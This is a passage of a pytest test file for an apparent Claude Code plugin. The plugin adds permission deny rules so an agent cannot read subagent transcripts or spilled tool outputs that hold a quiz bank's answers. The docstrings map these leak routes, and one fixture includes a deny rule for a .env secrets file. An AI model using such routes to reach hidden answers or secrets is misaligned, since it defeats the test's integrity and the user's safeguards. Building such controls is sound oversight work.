        return scrubbed_env(HOME=env["home"], CLAUDE_PLUGIN_ROOT=REPO_ROOT)

    @staticmethod
    def _settings_path(env):
        return os.path.join(env["project"], ".claude", "settings.local.json")

    def _settings(self, env):
        with open(self._settings_path(env), encoding="utf-8") as f:
            return json.load(f)

    def _rule(self, env):
        return f"Read(/{env['project_dir']}/*/subagents/**)"

    def _denied(self, env):
        if not os.path.exists(self._settings_path(env)):
            return []
        return self._settings(env).get("permissions", {}).get("deny", [])


@pytest.mark.slow
class TestSubagentTranscriptsAreOutOfReach(_ArmedProject):
    """holtz-start denies reads of the project's subagent transcripts (F2).

    Claude Code 2.1.327 keeps each subagent's transcript at
    ``<project dir>/<session>/subagents/agent-<id>.jsonl``, beside the session's
    own ``<project dir>/<session>.jsonl``, which every hook event names as
    ``transcript_path``; a completion notice's ``tasks/<id>.output`` is a
    symlink into that tree. The quiz-generation subagent's transcript holds the
    bank's answers. One ``Read(...)`` deny rule covers Read, Grep and Glob, and
    Claude Code merges it into the sandbox's ``denyRead`` for Bash.
    """

    def test_arming_denies_reads_of_every_session_s_subagents(self, project):
        receipt = self._verb(project, "holtz-start")
        assert receipt.startswith("HOLTZ ARMED"), receipt
        assert self._settings(project)["permissions"]["deny"] == [self._rule(project)]
        assert "subagent transcripts" in receipt, receipt

    def test_the_rule_is_an_absolute_path_rule(self, project):
        self._verb(project, "holtz-start")
        (rule,) = self._settings(project)["permissions"]["deny"]
        assert rule.startswith("Read(//"), rule

    def test_disarming_takes_the_rule_back_out(self, project):
        self._verb(project, "holtz-start")
        assert self._verb(project, "holtz-stop").startswith("HOLTZ STOPPED")
        assert not os.path.exists(self._settings_path(project))

    def test_the_user_s_own_rules_survive_both_directions(self, project):
        theirs = {"permissions": {"deny": ["Read(./.env)"], "allow": ["Bash(ls:*)"]}}
        os.makedirs(os.path.dirname(self._settings_path(project)))
        with open(self._settings_path(project), "w", encoding="utf-8") as f:
            json.dump(theirs, f)
        self._verb(project, "holtz-start")
        armed = self._settings(project)["permissions"]
        assert armed["deny"] == ["Read(./.env)", self._rule(project)]
        assert armed["allow"] == ["Bash(ls:*)"]
        self._verb(project, "holtz-stop")
        assert self._settings(project) == theirs

    def test_arming_twice_adds_the_rule_once(self, project):
        self._verb(project, "holtz-start")
        assert self._verb(project, "holtz-start").startswith("HOLTZ ARMED")
        assert self._settings(project)["permissions"]["deny"] == [self._rule(project)]
        self._verb(project, "holtz-stop")
        assert not os.path.exists(self._settings_path(project))

    def test_a_rule_the_user_already_had_stays_after_disarm(self, project):
        theirs = {"permissions": {"deny": [self._rule(project)]}}
        os.makedirs(os.path.dirname(self._settings_path(project)))
        with open(self._settings_path(project), "w", encoding="utf-8") as f:
            json.dump(theirs, f)
        self._verb(project, "holtz-start")
        assert self._settings(project)["permissions"]["deny"] == [self._rule(project)]
        self._verb(project, "holtz-stop")
        assert self._settings(project) == theirs

    def test_an_event_without_a_transcript_path_says_the_transcripts_are_open(self, project):
        receipt = self._verb(project, "holtz-start", transcript=False)
        assert receipt.startswith("HOLTZ ARMED"), receipt
        assert "permissions" not in self._settings(project)
        assert "subagent transcripts are readable" in receipt, receipt


# --- spill_guard.py (PostToolUse, SubagentStop) ---


@pytest.mark.slow
class TestSubagentSpillsAreOutOfReach(_ArmedProject):
    """A stopped subagent's spilled Bash output is read-denied (F2).

    A Bash result too large to inline lands in the session's ``tool-results/``,
    which the orchestrator shares, and its PostToolUse ``tool_response`` names
    the file as ``persistedOutputPath`` (observed on 2.1.327, with ``agent_id``
    on a subagent's call). Owner, 2026-11-18: deny a subagent's spills when it
    stops, so it keeps its own while it runs; the orchestrator's stay readable.
    """

    GUARD = os.path.join(ENFORCEMENT_HOOKS_DIR, "spill_guard.py")
    AGENT = "ab36dd32232910a59"

    def _guard(self, env, event):
        proc = subprocess.run(
            [sys.executable, self.GUARD],
            input=json.dumps(event), capture_output=True, text=True, timeout=60,
            env=self._env(env),
        )
        assert proc.returncode == 0, proc.stderr
        output = json.loads(proc.stdout)
        assert "systemMessage" not in output, output
        return output

    def _spill_path(self, env, name):
        return os.path.join(env["project_dir"], "7c2064fb", "tool-results", f"{name}.txt")

    def _bash(self, env, name, agent_id=AGENT, spilled=True):
        """A Bash PostToolUse event, shaped as 2.1.327 sends a spilled one."""
        response = {"stdout": "QZ " * 600, "stderr": "", "interrupted": False,
                    "isImage": False, "noOutputExpected": False}
        if spilled:
            response["persistedOutputPath"] = self._spill_path(env, name)
            response["persistedOutputSize"] = 78001
        event = {"hook_event_name": "PostToolUse", "tool_name": "Bash", "cwd": env["project"],
                 "tool_input": {"command": "python3 big.py"}, "tool_response": response}
        if agent_id:
            event["agent_id"] = agent_id
        self._guard(env, event)
        return f"Read(/{self._spill_path(env, name)})"

    def _stop(self, env, agent_id=AGENT):
        self._guard(env, {
            "hook_event_name": "SubagentStop", "cwd": env["project"], "agent_id": agent_id,
            "agent_type": "general-purpose", "stop_hook_active": False,
            "agent_transcript_path": os.path.join(
                env["project_dir"], "7c2064fb", "subagents", f"agent-{agent_id}.jsonl"),
            "last_assistant_message": "ok",
        })

    def test_a_stopped_subagent_s_spill_is_denied(self, project):
        self._verb(project, "holtz-start")
        rule = self._bash(project, "bakvp0bil")
        self._stop(project)
        assert rule in self._denied(project)

    def test_the_rule_is_an_absolute_path_rule(self, project):
        self._verb(project, "holtz-start")
        rule = self._bash(project, "bakvp0bil")
        self._stop(project)
        assert rule.startswith("Read(//"), rule

    def test_a_running_subagent_keeps_its_own_spills(self, project):
        self._verb(project, "holtz-start")
        rule = self._bash(project, "bakvp0bil")
        assert rule not in self._denied(project)

    def test_every_spill_of_the_stopping_subagent_is_denied(self, project):
        self._verb(project, "holtz-start")
        rules = [self._bash(project, name) for name in ("b1", "b2", "b3")]
        self._stop(project)
        assert all(rule in self._denied(project) for rule in rules), self._denied(project)

    def test_the_orchestrator_s_spills_stay_readable(self, project):
        self._verb(project, "holtz-start")
        rule = self._bash(project, "borch", agent_id=None)
        self._stop(project)
        assert rule not in self._denied(project)

    def test_another_subagent_s_stop_leaves_these_spills_readable(self, project):
        self._verb(project, "holtz-start")
        rule = self._bash(project, "bakvp0bil", agent_id="a1")
        self._stop(project, agent_id="a2")
        assert rule not in self._denied(project)
        self._stop(project, agent_id="a1")
        assert rule in self._denied(project)

    def test_a_command_that_did_not_spill_denies_nothing(self, project):
        self._verb(project, "holtz-start")
        self._bash(project, "bsmall", spilled=False)
        self._stop(project)
        assert self._denied(project) == [self._rule(project)]

    def test_holtz_stop_takes_the_spill_rules_back_out(self, project):
        self._verb(project, "holtz-start")
        self._bash(project, "bakvp0bil")
        self._stop(project)
        self._verb(project, "holtz-stop")
        assert not os.path.exists(self._settings_path(project))

    def test_a_spill_pending_at_holtz_stop_is_discarded(self, project):
        self._verb(project, "holtz-start")
        rule = self._bash(project, "bakvp0bil")
        self._verb(project, "holtz-stop")
        self._verb(project, "holtz-start")
        self._stop(project)
        assert rule not in self._denied(project)

    def test_nothing_is_recorded_before_holtz_start(self, project):
        rule = self._bash(project, "bakvp0bil")
        self._stop(project, agent_id="another")
        assert not os.path.exists(self._settings_path(project))
        self._verb(project, "holtz-start")
        self._stop(project)
        assert rule not in self._denied(project)

    def test_a_stop_after_holtz_stop_writes_nothing(self, project):
        self._verb(project, "holtz-start")
        self._bash(project, "bakvp0bil")
        self._verb(project, "holtz-stop")
        self._stop(project)
        assert not os.path.exists(self._settings_path(project))

    def test_a_worktree_subagent_s_spills_land_in_the_armed_settings(self, project):
        """A fix subagent in a linked worktree reports its own cwd; the rule
        belongs in the settings holtz-start wrote, which the session reads."""
        git = ["git", "-C", project["project"]]
        subprocess.run(["git", "init", "-q", project["project"]], check=True, env=scrubbed_env())
        subprocess.run([*git, "-c", "user.email=t@t", "-c", "user.name=t",
                        "commit", "-q", "--allow-empty", "-m", "x"], check=True, env=scrubbed_env())
        worktree = project["project"] + "-wt"
        subprocess.run([*git, "worktree", "add", "-q", worktree], check=True, env=scrubbed_env())
        try:
            self._verb(project, "holtz-start")
            rule = self._bash({**project, "project": worktree}, "bwt")
            self._stop({**project, "project": worktree})
            assert rule in self._denied(project)
            assert not os.path.exists(os.path.join(worktree, ".claude", "settings.local.json"))
        finally:
            shutil.rmtree(worktree, ignore_errors=True)

    def test_parallel_stops_each_land(self, project):
        self._verb(project, "holtz-start")
        agents = [f"agent{i}" for i in range(32)]
        rules = [self._bash(project, f"b{agent}", agent_id=agent) for agent in agents]
        procs = [
            subprocess.Popen(
                [sys.executable, self.GUARD], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                stderr=subprocess.PIPE, text=True, env=self._env(project),
            )
            for _ in agents
        ]
        for proc, agent in zip(procs, agents, strict=True):
            proc.stdin.write(json.dumps({
                "hook_event_name": "SubagentStop", "cwd": project["project"], "agent_id": agent,
            }))
            proc.stdin.close()
        for proc in procs:
            assert proc.wait(timeout=60) == 0, proc.stderr.read()
        denied = self._denied(project)
        assert [rule for rule in rules if rule not in denied] == []

    def test_the_guard_is_registered_on_both_events(self):
        with open(os.path.join(REPO_ROOT, "hooks", "hooks.json"), encoding="utf-8") as fh:
            config = json.load(fh)["hooks"]

        def registered(event, tool):
            return any(
                "enforcement/hooks/spill_guard.py" in hook["command"]
                for group in config.get(event, [])
                if group["matcher"] == "*" or tool in group["matcher"].split("|")
                for hook in group["hooks"]
            )

        assert registered("PostToolUse", "Bash")
        assert registered("SubagentStop", "*")


# --- post_tool_hook.py (PostToolUse) ---


class TestPostToolHook:
    """Tests for the post_tool_hook.py thin wrapper."""

    def test_allows_without_binary(self, tmp_path):
        """post_tool_hook degrades gracefully when no binary available."""
        event = {
            "tool_name": "Edit",
            "tool_input": {"file_path": "src/main.py"},
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "post_tool_hook.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("continue") is True

    @pytest.fixture
    def ptmod(self):
        """Load post_tool_hook module for unit testing."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "post_tool_hook",
            os.path.join(ENFORCEMENT_HOOKS_DIR, "post_tool_hook.py"),
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        return mod

    def test_enriches_read_line_span(self, ptmod):
        """post_tool_hook enriches file_read with offset/limit as line span."""
        record = {"event_type": "file_read", "fields": {"file_path": "src/main.py"}}
        tool_input = {"file_path": "src/main.py", "offset": "10", "limit": "50"}
        result = ptmod._enrich_tool_event(record, "Read", tool_input)
        assert result["fields"]["line_start"] == "10"
        assert result["fields"]["line_end"] == "59"
        assert result["fields"]["tool"] == "Read"

    def test_enriches_edit_lines_changed(self, ptmod):
        """post_tool_hook enriches source_edit with lines_changed from old_string."""
        record = {"event_type": "source_edit", "fields": {"file_path": "src/main.py"}}
        tool_input = {
            "file_path": "src/main.py",
            "old_string": "line1\nline2\nline3",
            "new_string": "new1\nnew2",
        }
        result = ptmod._enrich_tool_event(record, "Edit", tool_input)
        assert result["fields"]["lines_changed"] == "3"
        assert result["fields"]["edit_type"] == "partial"
        assert result["fields"]["tool"] == "Edit"

    def test_enriches_write_full_file(self, ptmod):
        """post_tool_hook marks Write as full_file edit."""
        record = {"event_type": "source_edit", "fields": {"file_path": "src/main.py"}}
        tool_input = {"file_path": "src/main.py", "content": "full file content"}
        result = ptmod._enrich_tool_event(record, "Write", tool_input)
        assert result["fields"]["edit_type"] == "full_file"
        assert result["fields"]["tool"] == "Write"

    def test_enriches_grep_search(self, ptmod):
        """post_tool_hook enriches file_search with pattern and path."""
        record = {"event_type": "file_search", "fields": {"file_path": ""}}
        tool_input = {"pattern": "TODO", "path": "src/"}
        result = ptmod._enrich_tool_event(record, "Grep", tool_input)
        assert result["fields"]["pattern"] == "TODO"
        assert result["fields"]["search_path"] == "src/"
        assert result["fields"]["tool"] == "Grep"

    def test_builds_bash_command_event(self, ptmod):
        """post_tool_hook builds bash_command event from tool_input."""
        result = ptmod._build_bash_event({"command": "git status"})
        assert result["event_type"] == "bash_command"
        assert result["fields"]["command"] == "git status"
